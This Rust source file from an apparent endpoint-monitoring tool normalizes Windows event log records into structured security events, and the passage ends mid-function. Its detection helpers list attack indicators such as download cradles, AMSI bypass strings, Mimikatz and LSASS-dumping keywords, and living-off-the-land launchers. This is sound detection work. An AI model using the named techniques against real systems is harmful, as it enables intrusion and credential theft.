//! Data-driven normalization of Windows event records into ILIOS [`Event`]s.
//!
//! [`RULES`] maps `(channel, provider, event id)` to the ILIOS category /
//! action vocabulary plus an extraction routine ([`Map`]) that fills the
//! structured sections (`auth`, `process`, `service`, `registry`, ...).
//! Everything not covered by a rule becomes `category = log`,
//! `action = log_record` with the EventData in `fields`.

use ilios_core::{
    Actor, AuthInfo, Event, EventCategory, EventSource, FileInfo, NetworkInfo, Outcome, PrivacyPolicy, ProcessInfo, RegistryInfo,
    ServiceInfo, Severity,
};
use serde_json::Value;

use super::xml::ParsedEvent;
use crate::util::{basename, cap};

pub(crate) const MODULE_ID: &str = "windows.eventlog";

pub(crate) const SEC: &str = "Security";
pub(crate) const SYS: &str = "System";
pub(crate) const APP: &str = "Application";
pub(crate) const PSOP: &str = "Microsoft-Windows-PowerShell/Operational";
pub(crate) const WINPS: &str = "Windows PowerShell";
pub(crate) const DEF: &str = "Microsoft-Windows-Windows Defender/Operational";
pub(crate) const TASK: &str = "Microsoft-Windows-TaskScheduler/Operational";
pub(crate) const FW: &str = "Microsoft-Windows-Windows Firewall With Advanced Security/Firewall";
pub(crate) const SYSMON: &str = "Microsoft-Windows-Sysmon/Operational";
pub(crate) const LSM: &str = "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational";
pub(crate) const DNS: &str = "Microsoft-Windows-DNS-Client/Operational";

const P_AUDIT: &str = "Microsoft-Windows-Security-Auditing";
const P_EVTLOG: &str = "Microsoft-Windows-Eventlog";
const P_SCM: &str = "Service Control Manager";

/// Extraction routine of a rule.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Map {
    Logon,
    Logoff,
    ExplicitCreds,
    SpecialPriv,
    ProcStart,
    ProcStop,
    UserAccount,
    GroupChange,
    GroupMember,
    ServiceInstall,
    TaskSecurity,
    AuditPolicy,
    LogCleared,
    RegistryValue,
    ObjectAccess,
    ShareAccess,
    Wfp,
    FwRuleSecurity,
    Kerberos,
    Ntlm,
    SessionReconnect,
    Scm7036,
    Scm7040,
    ScmFailure,
    Boot,
    PsScriptBlock,
    PsModule,
    PsClassic,
    DefenderDetect,
    DefenderConfig,
    DefenderUpdate,
    TaskOp,
    FwRule,
    FwProfile,
    AppError,
    LsmSession,
    DnsClient,
    SysmonProcess,
    SysmonNetwork,
    SysmonFile,
    SysmonRegistry,
    SysmonDns,
}

/// One row of the normalization table.
#[derive(Debug, Clone, Copy)]
pub(crate) struct Rule {
    pub channel: &'static str,
    /// `None` matches any provider.
    pub provider: Option<&'static str>,
    pub ids: &'static [u32],
    pub category: EventCategory,
    pub action: &'static str,
    pub severity: Severity,
    pub outcome: Outcome,
    pub map: Map,
    pub tags: &'static [&'static str],
}

macro_rules! rule {
    ($ch:expr, $prov:expr, [$($id:expr),+], $cat:ident, $act:expr, $sev:ident, $out:ident, $map:ident $(, [$($tag:expr),*])?) => {
        Rule {
            channel: $ch,
            provider: $prov,
            ids: &[$($id),+],
            category: EventCategory::$cat,
            action: $act,
            severity: Severity::$sev,
            outcome: Outcome::$out,
            map: Map::$map,
            tags: &[$($($tag),*)?],
        }
    };
}

/// The normalization table. First match wins.
pub(crate) static RULES: &[Rule] = &[
    // ---------------- Security: authentication ----------------
    rule!(SEC, Some(P_AUDIT), [4624], Authentication, "login_success", Info, Success, Logon),
    rule!(SEC, Some(P_AUDIT), [4625], Authentication, "login_failed", Low, Failure, Logon),
    rule!(SEC, Some(P_AUDIT), [4634, 4647], Authentication, "logout", Info, Success, Logoff),
    rule!(SEC, Some(P_AUDIT), [4648], Authentication, "explicit_credentials", Low, Success, ExplicitCreds),
    rule!(SEC, Some(P_AUDIT), [4672], Authentication, "special_privileges_logon", Info, Success, SpecialPriv),
    rule!(SEC, Some(P_AUDIT), [4768], Authentication, "login_success", Info, Success, Kerberos, ["kerberos"]),
    rule!(SEC, Some(P_AUDIT), [4769], Authentication, "service_ticket", Info, Success, Kerberos, ["kerberos"]),
    rule!(SEC, Some(P_AUDIT), [4771], Authentication, "login_failed", Low, Failure, Kerberos, ["kerberos"]),
    rule!(SEC, Some(P_AUDIT), [4776], Authentication, "login_success", Info, Success, Ntlm, ["ntlm"]),
    rule!(SEC, Some(P_AUDIT), [4778], Authentication, "session_open", Info, Success, SessionReconnect),
    rule!(SEC, Some(P_AUDIT), [4779], Authentication, "session_close", Info, Success, SessionReconnect),
    rule!(SEC, Some(P_AUDIT), [4740], Authentication, "account_locked", Medium, Success, UserAccount),
    // ---------------- Security: processes ----------------
    rule!(SEC, Some(P_AUDIT), [4688], Process, "process_start", Info, Success, ProcStart),
    rule!(SEC, Some(P_AUDIT), [4689], Process, "process_stop", Info, Success, ProcStop),
    // ---------------- Security: accounts & groups ----------------
    rule!(SEC, Some(P_AUDIT), [4720], Account, "user_create", Medium, Success, UserAccount),
    rule!(SEC, Some(P_AUDIT), [4726], Account, "user_delete", Medium, Success, UserAccount),
    rule!(SEC, Some(P_AUDIT), [4722, 4725, 4738, 4767], Account, "user_modify", Low, Success, UserAccount),
    rule!(SEC, Some(P_AUDIT), [4723, 4724], Account, "password_change", Low, Success, UserAccount),
    rule!(SEC, Some(P_AUDIT), [4727, 4731, 4754], Account, "group_create", Low, Success, GroupChange),
    rule!(SEC, Some(P_AUDIT), [4730, 4734, 4758], Account, "group_delete", Medium, Success, GroupChange),
    rule!(SEC, Some(P_AUDIT), [4735, 4737, 4755], Account, "group_modify", Low, Success, GroupChange),
    rule!(SEC, Some(P_AUDIT), [4728, 4732, 4756], Account, "group_member_add", Medium, Success, GroupMember),
    rule!(SEC, Some(P_AUDIT), [4729, 4733, 4757], Account, "group_member_remove", Low, Success, GroupMember),
    // ---------------- Security: persistence / policy ----------------
    rule!(SEC, Some(P_AUDIT), [4697], Service, "service_install", Medium, Success, ServiceInstall, ["persistence"]),
    rule!(SEC, Some(P_AUDIT), [4698], ScheduledTask, "task_create", Medium, Success, TaskSecurity, ["persistence"]),
    rule!(SEC, Some(P_AUDIT), [4699], ScheduledTask, "task_delete", Low, Success, TaskSecurity),
    rule!(SEC, Some(P_AUDIT), [4700, 4701, 4702], ScheduledTask, "task_modify", Low, Success, TaskSecurity),
    rule!(SEC, Some(P_AUDIT), [4719], Configuration, "audit_policy_change", High, Success, AuditPolicy, ["defense_evasion"]),
    rule!(SEC, Some(P_EVTLOG), [1102], Configuration, "log_cleared", High, Success, LogCleared, ["defense_evasion"]),
    rule!(SEC, Some(P_AUDIT), [4657], Registry, "registry_set", Info, Success, RegistryValue),
    rule!(SEC, Some(P_AUDIT), [4663], File, "object_access", Info, Success, ObjectAccess),
    rule!(SEC, Some(P_AUDIT), [4660], File, "object_delete", Info, Success, ObjectAccess),
    rule!(SEC, Some(P_AUDIT), [5140, 5145], Network, "share_access", Info, Success, ShareAccess),
    rule!(SEC, Some(P_AUDIT), [5156], Network, "firewall_allow", Info, Success, Wfp),
    rule!(SEC, Some(P_AUDIT), [5157], Network, "firewall_block", Low, Failure, Wfp),
    rule!(SEC, Some(P_AUDIT), [4946, 4947, 4948, 4949, 4950], Network, "firewall_rule_change", Low, Success, FwRuleSecurity, ["firewall"]),
    // ---------------- System ----------------
    rule!(SYS, Some(P_SCM), [7045], Service, "service_install", Medium, Success, ServiceInstall, ["persistence"]),
    rule!(SYS, Some(P_SCM), [7036], Service, "service_state_change", Info, Success, Scm7036),
    rule!(SYS, Some(P_SCM), [7040], Service, "service_config_change", Low, Success, Scm7040),
    rule!(SYS, Some(P_SCM), [7031, 7034], Service, "service_failed", Low, Failure, ScmFailure),
    rule!(SYS, Some(P_EVTLOG), [104], Configuration, "log_cleared", High, Success, LogCleared, ["defense_evasion"]),
    rule!(SYS, Some("User32"), [1074], Kernel, "shutdown_initiated", Info, Success, Boot),
    rule!(SYS, Some("EventLog"), [6005], Kernel, "system_start", Info, Success, Boot),
    rule!(SYS, Some("EventLog"), [6006], Kernel, "system_shutdown", Info, Success, Boot),
    rule!(SYS, Some("EventLog"), [6008], Kernel, "unexpected_shutdown", Medium, Failure, Boot),
    // ---------------- PowerShell ----------------
    rule!(PSOP, Some("Microsoft-Windows-PowerShell"), [4104], Process, "script_execution", Info, Success, PsScriptBlock, ["powershell"]),
    rule!(PSOP, Some("Microsoft-Windows-PowerShell"), [4103], Process, "script_execution", Info, Success, PsModule, ["powershell"]),
    rule!(WINPS, Some("PowerShell"), [400], Process, "shell_execution", Info, Success, PsClassic, ["powershell"]),
    rule!(WINPS, Some("PowerShell"), [403], Process, "shell_stop", Info, Success, PsClassic, ["powershell"]),
    rule!(WINPS, Some("PowerShell"), [600], Process, "shell_provider_start", Info, Success, PsClassic, ["powershell"]),
    // ---------------- Defender ----------------
    rule!(DEF, None, [1116, 1006, 1015], Malware, "malware_detected", High, Success, DefenderDetect, ["defender"]),
    rule!(DEF, None, [1117, 1007], Malware, "malware_action", Medium, Success, DefenderDetect, ["defender"]),
    rule!(DEF, None, [1008, 1118, 1119], Malware, "malware_action", High, Failure, DefenderDetect, ["defender"]),
    rule!(DEF, None, [5001, 5010, 5012], Malware, "protection_disabled", High, Success, DefenderConfig, ["defender", "defense_evasion"]),
    rule!(DEF, None, [5004, 5007, 5013], Configuration, "config_change", Low, Success, DefenderConfig, ["defender"]),
    rule!(DEF, None, [2001, 2003, 2006], Malware, "update_failed", Medium, Failure, DefenderUpdate, ["defender"]),
    // ---------------- Task Scheduler ----------------
    rule!(TASK, None, [106], ScheduledTask, "task_create", Medium, Success, TaskOp, ["persistence"]),
    rule!(TASK, None, [140], ScheduledTask, "task_modify", Low, Success, TaskOp),
    rule!(TASK, None, [141], ScheduledTask, "task_delete", Low, Success, TaskOp),
    rule!(TASK, None, [200], ScheduledTask, "task_run", Info, Success, TaskOp),
    rule!(TASK, None, [201], ScheduledTask, "task_complete", Info, Success, TaskOp),
    // ---------------- Firewall ----------------
    rule!(FW, None, [2004, 2097], Network, "firewall_rule_change", Low, Success, FwRule, ["firewall"]),
    rule!(FW, None, [2005, 2099], Network, "firewall_rule_change", Low, Success, FwRule, ["firewall"]),
    rule!(FW, None, [2006, 2052, 2033], Network, "firewall_rule_change", Low, Success, FwRule, ["firewall"]),
    rule!(FW, None, [2003], Configuration, "config_change", Low, Success, FwProfile, ["firewall"]),
    // ---------------- Application ----------------
    rule!(APP, Some("Application Error"), [1000], Application, "app_error", Low, Failure, AppError),
    rule!(APP, Some("Windows Error Reporting"), [1001], Application, "app_error", Info, Failure, AppError),
    rule!(APP, Some("Application Hang"), [1002], Application, "app_error", Low, Failure, AppError),
    // ---------------- Terminal Services LSM ----------------
    rule!(LSM, None, [21, 25], Authentication, "session_open", Info, Success, LsmSession),
    rule!(LSM, None, [23, 24], Authentication, "session_close", Info, Success, LsmSession),
    // ---------------- DNS client ----------------
    rule!(DNS, None, [3008], Network, "dns_query", Info, Success, DnsClient),
    // ---------------- Sysmon ----------------
    rule!(SYSMON, None, [1], Process, "process_start", Info, Success, SysmonProcess, ["sysmon"]),
    rule!(SYSMON, None, [5], Process, "process_stop", Info, Success, SysmonProcess, ["sysmon"]),
    rule!(SYSMON, None, [3], Network, "connection_open", Info, Success, SysmonNetwork, ["sysmon"]),
    rule!(SYSMON, None, [11], File, "file_create", Info, Success, SysmonFile, ["sysmon"]),
    rule!(SYSMON, None, [23, 26], File, "file_delete", Info, Success, SysmonFile, ["sysmon"]),
    rule!(SYSMON, None, [12, 13, 14], Registry, "registry_set", Info, Success, SysmonRegistry, ["sysmon"]),
    rule!(SYSMON, None, [22], Network, "dns_query", Info, Success, SysmonDns, ["sysmon"]),
];

/// Find the rule for an event.
pub(crate) fn find_rule(ev: &ParsedEvent) -> Option<&'static Rule> {
    RULES.iter().find(|r| {
        r.ids.contains(&ev.event_id) && ev.is_channel(r.channel) && r.provider.is_none_or(|p| p.eq_ignore_ascii_case(&ev.provider))
    })
}

/// Options controlling normalization.
#[derive(Debug, Clone)]
pub(crate) struct NormalizeOptions {
    pub privacy: PrivacyPolicy,
    /// Upper bound for PowerShell script text / payload (chars).
    pub max_script_len: usize,
    /// Upper bound for EventData values copied to `fields` (chars).
    pub max_value_len: usize,
}

impl Default for NormalizeOptions {
    fn default() -> Self {
        NormalizeOptions { privacy: PrivacyPolicy::default(), max_script_len: 16_384, max_value_len: 2048 }
    }
}

/// EventData names that carry command lines / script content. They are never
/// copied verbatim into `fields`; the mappers apply the privacy policy.
const SENSITIVE: &[&str] =
    &["CommandLine", "ParentCommandLine", "ScriptBlockText", "Payload", "ContextInfo", "TaskContent", "TaskContentNew"];

/// Normalize one parsed event. `message` is an optional rendered (localized)
/// message used for generic `log` records.
pub(crate) fn normalize(pe: &ParsedEvent, opts: &NormalizeOptions, message: Option<String>, raw: Option<&str>) -> Event {
    let rule = find_rule(pe);
    let (category, action, severity, outcome) = match rule {
        Some(r) => (r.category, r.action, r.severity, r.outcome),
        None => (EventCategory::Log, "log_record", level_severity(pe.level), Outcome::Unknown),
    };
    let mut ev = Event::new(MODULE_ID, category, action).severity(severity).outcome(outcome);
    ev.os = ilios_core::OsFamily::Windows;
    if let Some(ts) = pe.time_created {
        ev.ts = ts;
    }
    ev.source = Some(EventSource {
        kind: "eventlog".into(),
        name: Some(pe.channel.clone()),
        provider: Some(pe.provider.clone()),
        code: Some(pe.event_id.to_string()),
        record_id: pe.record_id.map(|r| r.to_string()),
    });
    ev.fields.insert("EventID".into(), Value::from(pe.event_id));
    ev.fields.insert("Level".into(), Value::from(pe.level));
    if !pe.computer.is_empty() {
        ev.fields.insert("Computer".into(), Value::from(pe.computer.clone()));
    }
    // Multi-classic PowerShell carries the host command line in an unnamed
    // field; exclude all unnamed data for it.
    let skip_unnamed = rule.is_some_and(|r| r.map == Map::PsClassic);
    for (i, (name, value)) in pe.data.iter().enumerate() {
        let key = match name {
            Some(n) => n.clone(),
            None if skip_unnamed => continue,
            None => format!("data_{i}"),
        };
        if SENSITIVE.iter().any(|s| s.eq_ignore_ascii_case(&key)) {
            continue;
        }
        ev.fields.insert(key, Value::from(cap(value, opts.max_value_len)));
    }
    for (name, value) in &pe.user_data {
        if !SENSITIVE.iter().any(|s| s.eq_ignore_ascii_case(name)) {
            ev.fields.entry(name.clone()).or_insert_with(|| Value::from(cap(value, opts.max_value_len)));
        }
    }
    if let Some(r) = rule {
        ev.tags.extend(r.tags.iter().map(|t| t.to_string()));
        apply_map(r.map, pe, &mut ev, opts);
    }
    if ev.message.is_empty() {
        ev.message = match message {
            Some(m) if !m.trim().is_empty() => cap(m.trim(), opts.privacy.max_field_len),
            _ => format!("{} event {} ({})", pe.provider, pe.event_id, pe.channel),
        };
    }
    if opts.privacy.collect_raw
        && let Some(r) = raw
    {
        ev.raw = Some(cap(r, opts.privacy.max_field_len));
    }
    ev.tags.sort();
    ev.tags.dedup();
    ev
}

fn level_severity(level: u8) -> Severity {
    match level {
        1 => Severity::Medium,
        2 | 3 => Severity::Low,
        _ => Severity::Info,
    }
}

// ---------------------------------------------------------------------------
// Value helpers
// ---------------------------------------------------------------------------

/// `0x1a4` or `420` → 420.
pub(crate) fn num(s: &str) -> Option<u64> {
    let s = s.trim();
    if let Some(h) = s.strip_prefix("0x").or_else(|| s.strip_prefix("0X")) { u64::from_str_radix(h, 16).ok() } else { s.parse().ok() }
}

fn pid(pe: &ParsedEvent, name: &str) -> Option<u32> {
    pe.val(name).and_then(|v| num(&v)).and_then(|v| u32::try_from(v).ok())
}

fn ip(pe: &ParsedEvent, name: &str) -> Option<String> {
    let v = pe.val(name)?;
    let v = v.strip_prefix("::ffff:").unwrap_or(&v).to_string();
    v.parse::<std::net::IpAddr>().ok().map(|_| v)
}

fn port(pe: &ParsedEvent, name: &str) -> Option<u16> {
    pe.val(name).and_then(|v| v.parse::<u16>().ok()).filter(|p| *p != 0)
}

fn join_user(domain: Option<String>, user: Option<String>) -> Option<String> {
    match (domain, user) {
        (Some(d), Some(u)) => Some(format!("{d}\\{u}")),
        (None, Some(u)) => Some(u),
        _ => None,
    }
}

fn subject(pe: &ParsedEvent) -> Option<Actor> {
    let a = Actor {
        user: pe.val("SubjectUserName"),
        domain: pe.val("SubjectDomainName"),
        id: pe.val("SubjectUserSid"),
        effective_id: None,
        session: pe.val("SubjectLogonId"),
    };
    (a.user.is_some() || a.id.is_some()).then_some(a)
}

fn set_field(ev: &mut Event, k: &str, v: Option<impl Into<Value>>) {
    if let Some(v) = v {
        ev.fields.insert(k.to_string(), v.into());
    }
}

/// Windows logon type → descriptive name.
pub(crate) fn logon_type_name(t: &str) -> Option<&'static str> {
    Some(match t {
        "0" => "system",
        "2" => "interactive",
        "3" => "network",
        "4" => "batch",
        "5" => "service",
        "7" => "unlock",
        "8" => "network_cleartext",
        "9" => "new_credentials",
        "10" => "remote_interactive",
        "11" => "cached_interactive",
        "12" => "cached_remote_interactive",
        "13" => "cached_unlock",
        _ => return None,
    })
}

/// NTSTATUS of a failed logon → reason text.
pub(crate) fn ntstatus_reason(code: u64) -> Option<&'static str> {
    Some(match code {
        0xC000_005E => "no logon servers available",
        0xC000_0064 => "user name does not exist",
        0xC000_006A => "wrong password",
        0xC000_006C => "password policy not met",
        0xC000_006D => "bad user name or authentication information",
        0xC000_006E => "account restriction",
        0xC000_006F => "logon outside allowed hours",
        0xC000_0070 => "logon from unauthorized workstation",
        0xC000_0071 => "password expired",
        0xC000_0072 => "account disabled",
        0xC000_00DC => "domain server in wrong state",
        0xC000_0133 => "clock skew between DC and host",
        0xC000_015B => "logon type not granted",
        0xC000_018C => "trust relationship failed",
        0xC000_0192 => "Netlogon service not started",
        0xC000_0193 => "account expired",
        0xC000_0224 => "password must change at next logon",
        0xC000_0234 => "account locked out",
        0xC000_0413 => "authentication firewall: machine not allowed",
        _ => return None,
    })
}

/// Kerberos result code → reason.
pub(crate) fn kerberos_reason(code: u64) -> Option<&'static str> {
    Some(match code {
        0x6 => "client not found in Kerberos database",
        0x7 => "server not found in Kerberos database",
        0xC => "KDC policy rejects request",
        0x12 => "client credentials revoked (disabled, expired or locked out)",
        0x17 => "password expired",
        0x18 => "pre-authentication failed (wrong password)",
        0x1B => "server requires user-to-user authentication",
        0x20 => "ticket expired",
        0x25 => "clock skew too great",
        _ => return None,
    })
}

fn failure_reason(pe: &ParsedEvent) -> Option<String> {
    let status = pe.val("Status").and_then(|s| num(&s));
    let sub = pe.val("SubStatus").and_then(|s| num(&s)).filter(|s| *s != 0);
    let code = match (status, sub) {
        (Some(0xC000_006D), Some(s)) | (None, Some(s)) => s,
        (Some(s), _) => s,
        (None, None) => return pe.val("FailureReason"),
    };
    Some(match ntstatus_reason(code) {
        Some(r) => format!("{r} (0x{code:08X})"),
        None => format!("status 0x{code:08X}"),
    })
}

fn integrity_label(sid: &str) -> String {
    crate::host::integrity_from_sid(sid).to_string()
}

/// `\REGISTRY\MACHINE\X` → `HKLM\X`, `\REGISTRY\USER\X` → `HKU\X`.
pub(crate) fn native_reg_path(p: &str) -> String {
    let up = p.to_ascii_uppercase();
    for (pre, rep) in [(r"\REGISTRY\MACHINE", "HKLM"), (r"\REGISTRY\USER", "HKU"), ("HKEY_LOCAL_MACHINE", "HKLM")] {
        if up.starts_with(pre) {
            return format!("{rep}{}", &p[pre.len()..]);
        }
    }
    p.to_string()
}

fn privileged_group(sid: Option<&str>) -> bool {
    match sid {
        Some(s) => {
            s == "S-1-5-32-544"
                || s == "S-1-5-32-548"
                || s == "S-1-5-32-549"
                || s == "S-1-5-32-551"
                || s == "S-1-5-32-555"
                || (s.starts_with("S-1-5-21-") && (s.ends_with("-512") || s.ends_with("-518") || s.ends_with("-519")))
        }
        None => false,
    }
}

/// Suspicious service / task binary locations and launchers.
pub(crate) fn suspicious_command(cmd: &str) -> bool {
    let l = cmd.to_ascii_lowercase();
    [
        "cmd.exe /c",
        "cmd /c",
        "%comspec%",
        "powershell",
        "pwsh",
        "mshta",
        "rundll32",
        "regsvr32",
        "wscript",
        "cscript",
        "\\appdata\\",
        "\\temp\\",
        "\\users\\public\\",
        "\\programdata\\",
        "certutil",
        "bitsadmin",
    ]
    .iter()
    .any(|p| l.contains(p))
        || l.trim_start_matches('"').starts_with("\\\\")
}

/// Indicators of malicious intent in PowerShell command lines / script text.
pub(crate) fn script_indicators(text: &str) -> Vec<&'static str> {
    let l = text.to_ascii_lowercase();
    let mut out = Vec::new();
    let has = |pats: &[&str]| pats.iter().any(|p| l.contains(p));
    // -e, -en, -enc, ... -encodedcommand as a standalone switch
    let encoded = l.split_whitespace().any(|tok| {
        let Some(t) = tok.strip_prefix('-').or_else(|| tok.strip_prefix('/')) else { return false };
        t == "ec" || (t.starts_with('e') && "encodedcommand".starts_with(t))
    });
    if encoded {
        out.push("encoded_command");
    }
    if has(&["frombase64string"]) {
        out.push("base64_decode");
    }
    if has(&[
        "downloadstring",
        "downloadfile",
        "downloaddata",
        "net.webclient",
        "invoke-webrequest",
        "invoke-restmethod",
        "start-bitstransfer",
        "msxml2.xmlhttp",
        "winhttp.winhttprequest",
        "iwr http",
        "irm http",
    ]) {
        out.push("download_cradle");
    }
    if has(&["invoke-expression", "iex(", "iex (", "| iex", "|iex"]) {
        out.push("invoke_expression");
    }
    if has(&["amsiutils", "amsiinitfailed", "amsiscanbuffer", "amsicontext"]) {
        out.push("amsi_bypass");
    }
    if has(&["reflection.assembly]::load", "[system.reflection.assembly]", "assembly]::load(", "::loadfile("]) {
        out.push("reflection_load");
    }
    if has(&["mimikatz", "sekurlsa", "lsadump", "invoke-mimikatz", "minidump"]) {
        out.push("credential_access");
    }
    if has(&["-w hidden", "-windowstyle hidden", "-win hidden", "windowstyle hidden"]) {
        out.push("hidden_window");
    }
    if has(&["-ep bypass", "-executionpolicy bypass", "-exec bypass", "-executionpolicy unrestricted"]) {
        out.push("execution_policy_bypass");
    }
    if has(&["set-mppreference", "add-mppreference"]) {
        out.push("defender_tamper");
    }
    if l.matches("[char]").count() >= 5 || text.matches('`').count() >= 15 {
        out.push("obfuscation");
    }
    out
}

/// Severity from script indicators.
fn indicator_severity(ind: &[&str], base: Severity) -> Severity {
    const STRONG: &[&str] =
        &["encoded_command", "download_cradle", "amsi_bypass", "credential_access", "reflection_load", "defender_tamper"];
    let strong = ind.iter().filter(|i| STRONG.contains(i)).count();
    let s = match strong {
        0 if ind.is_empty() => Severity::Info,
        0 => Severity::Low,
        1 => Severity::Medium,
        _ => Severity::High,
    };
    s.max(base)
}

/// Parse `Key=Value` / `Key = Value` lines (classic PowerShell, 4103 ContextInfo).
pub(crate) fn kv_lines(text: &str) -> Vec<(String, String)> {
    text.lines()
        .filter_map(|l| {
            let (k, v) = l.split_once('=')?;
            let k = k.trim();
            (!k.is_empty()).then(|| (k.to_string(), v.trim().to_string()))
        })
        .collect()
}

fn kv_get<'a>(kv: &'a [(String, String)], key: &str) -> Option<&'a str> {
    kv.iter()
        .find(|(k, _)| k.replace(' ', "").eq_ignore_ascii_case(&key.replace(' ', "")))
        .map(|(_, v)| v.as_str())
        .filter(|v| !v.is_empty())
}

/// Decode a UTF-16LE service name from a hex `<Binary>` blob.
pub(crate) fn binary_utf16(hex: &str) -> Option<String> {
    let bytes: Vec<u8> = (0..hex.len() / 2).filter_map(|i| u8::from_str_radix(&hex[i * 2..i * 2 + 2], 16).ok()).collect();
    let units: Vec<u16> = bytes.as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
    let s = crate::util::from_wide(&units);
    (!s.is_empty() && s.chars().all(|c| !c.is_control())).then_some(s)
}

/// Localized SCM state text → running / stopped.
fn scm_state(text: &str) -> Option<&'static str> {
    let l = text.to_lowercase();
    const RUNNING: &[&str] =
        &["running", "uruchomion", "wird ausgeführt", "en cours d'exécution", "en ejecución", "in esecuzione", "em execução", "actief"];
    const STOPPED: &[&str] = &["stopped", "zatrzyman", "beendet", "arrêté", "detenido", "arrestato", "parado", "gestopt"];
    if RUNNING.iter().any(|w| l.contains(w)) {
        Some("running")
    } else if STOPPED.iter().any(|w| l.contains(w)) {
        Some("stopped")
    } else {
        None
    }
}

/// Command / arguments of the first Exec action of a task XML definition.
pub(crate) fn task_exec(xml: &str) -> Option<(String, Option<String>)> {
    let doc = roxmltree::Document::parse(xml).ok()?;
    let exec = doc.descendants().find(|n| n.has_tag_name("Exec") || n.tag_name().name() == "Exec")?;
    let child = |name: &str| {
        exec.children().find(|c| c.tag_name().name() == name).and_then(|c| c.text()).map(|t| t.trim().to_string()).filter(|t| !t.is_empty())
    };
    Some((child("Command")?, child("Arguments")))
}

// ---------------------------------------------------------------------------
// Mappers
// ---------------------------------------------------------------------------

fn apply_map(map: Map, pe: &ParsedEvent, ev: &mut Event, o: &NormalizeOptions) {
    match map {
        Map::Logon => map_logon(pe, ev),
        Map::Logoff => {
            let user = pe.val("TargetUserName");
            ev.auth = Some(AuthInfo {
                user: user.clone(),
                domain: pe.val("TargetDomainName"),
                logon_type: pe.val("LogonType"),
                ..Default::default()
            });
            ev.actor = Some(Actor {
                user,
                domain: pe.val("TargetDomainName"),
                id: pe.val("TargetUserSid"),
                session: pe.val("TargetLogonId"),
                ..Default::default()
            });
            ev.message = format!("Logoff of {}", join_user(pe.val("TargetDomainName"), pe.val("TargetUserName")).unwrap_or_default());
        }
        Map::ExplicitCreds => {
            ev.actor = subject(pe);
            ev.auth = Some(AuthInfo {
                user: pe.val("TargetUserName"),
                domain: pe.val("TargetDomainName"),
                src_ip: ip(pe, "IpAddress"),
                src_port: port(pe, "IpPort"),
                target_user: pe.val("TargetUserName"),
                ..Default::default()
            });
            set_field(ev, "target_server", pe.val("TargetServerName"));
            ev.process = proc_basic(pe.val("ProcessName"), pid(pe, "ProcessId"));
            ev.message = format!(
                "{} used explicit credentials of {} for {}",
                join_user(pe.val("SubjectDomainName"), pe.val("SubjectUserName")).unwrap_or_default(),
                join_user(pe.val("TargetDomainName"), pe.val("TargetUserName")).unwrap_or_default(),
                pe.val("TargetServerName").unwrap_or_default()
            );
        }
        Map::SpecialPriv => {
            ev.actor = subject(pe);
            let privs: Vec<Value> =
                pe.val("PrivilegeList").map(|p| p.split_whitespace().map(|s| Value::from(s.to_string())).collect()).unwrap_or_default();
            ev.fields.insert("privileges".into(), Value::Array(privs));
            ev.message = format!(
                "Special privileges assigned to logon of {}",
                join_user(pe.val("SubjectDomainName"), pe.val("SubjectUserName")).unwrap_or_default()
            );
        }
        Map::Kerberos => map_kerberos(pe, ev),
        Map::Ntlm => {
            let ok = pe.val("Status").and_then(|s| num(&s)) == Some(0);
            if !ok {
                ev.action = "login_failed".into();
                ev.outcome = Outcome::Failure;
                ev.severity = Severity::Low;
            }
            ev.auth = Some(AuthInfo {
                user: pe.val("TargetUserName"),
                method: Some("ntlm".into()),
                src_host: pe.val("Workstation"),
                reason: if ok { None } else { failure_reason(pe) },
                ..Default::default()
            });
            set_field(ev, "ntlm_op", Some("credential_validation"));
            ev.message = format!(
                "NTLM credential validation for {} from {}: {}",
                pe.val("TargetUserName").unwrap_or_default(),
                pe.val("Workstation").unwrap_or_default(),
                if ok { "success" } else { "failure" }
            );
        }
        Map::SessionReconnect => {
            ev.auth = Some(AuthInfo {
                user: pe.val("AccountName"),
                domain: pe.val("AccountDomain"),
                service: Some("rdp".into()),
                src_ip: ip(pe, "ClientAddress"),
                src_host: pe.val("ClientName"),
                ..Default::default()
            });
            ev.actor = Some(Actor {
                user: pe.val("AccountName"),
                domain: pe.val("AccountDomain"),
                session: pe.val("LogonID"),
                ..Default::default()
            });
            set_field(ev, "session_name", pe.val("SessionName"));
            set_field(ev, "change", Some(if pe.event_id == 4778 { "reconnected" } else { "disconnected" }));
            ev.message = format!(
                "Session {} {} for {}",
                pe.val("SessionName").unwrap_or_default(),
                if pe.event_id == 4778 { "reconnected" } else { "disconnected" },
                pe.val("AccountName").unwrap_or_default()
            );
        }
        Map::ProcStart => map_proc_start(pe, ev, o),
        Map::ProcStop => {
            ev.actor = subject(pe);
            let exe = pe.val("ProcessName");
            ev.process = Some(ProcessInfo {
                pid: pid(pe, "ProcessId"),
                name: exe.as_deref().map(basename),
                exe: exe.clone(),
                exit_code: pe.val("Status").and_then(|s| num(&s)).map(|v| v as i64),
                ..Default::default()
            });
            ev.message = format!("Process exited: {}", exe.unwrap_or_default());
        }
        Map::UserAccount => map_user_account(pe, ev),
        Map::GroupChange => {
            ev.actor = subject(pe);
            set_field(ev, "group", pe.val("TargetUserName"));
            set_field(ev, "group_domain", pe.val("TargetDomainName"));
            set_field(ev, "group_sid", pe.val("TargetSid"));
            if privileged_group(pe.val("TargetSid").as_deref()) {
                ev.severity = ev.severity.max(Severity::High);
                ev.tags.push("privileged_group".into());
            }
            ev.message = format!("Group {}: {}", ev.action.replace("group_", ""), pe.val("TargetUserName").unwrap_or_default());
        }
        Map::GroupMember => {
            ev.actor = subject(pe);
            let member = pe.val("MemberName").or_else(|| pe.val("MemberSid"));
            set_field(ev, "group", pe.val("TargetUserName"));
            set_field(ev, "group_domain", pe.val("TargetDomainName"));
            set_field(ev, "group_sid", pe.val("TargetSid"));
            set_field(ev, "member_name", pe.val("MemberName"));
            set_field(ev, "member_sid", pe.val("MemberSid"));
            if privileged_group(pe.val("TargetSid").as_deref()) {
                ev.severity = if ev.action == "group_member_add" { Severity::High } else { Severity::Medium };
                ev.tags.push("privileged_group".into());
            }
            ev.message = format!(
                "{} {} group {}",
                member.unwrap_or_default(),
                if ev.action == "group_member_add" { "added to" } else { "removed from" },
                pe.val("TargetUserName").unwrap_or_default()
            );
        }
        Map::ServiceInstall => {
            ev.actor = subject(pe);
            let exe = pe.val("ImagePath").or_else(|| pe.val("ServiceFileName"));
            let name = pe.val("ServiceName").unwrap_or_default();
            ev.service = Some(ServiceInfo {
                name: name.clone(),
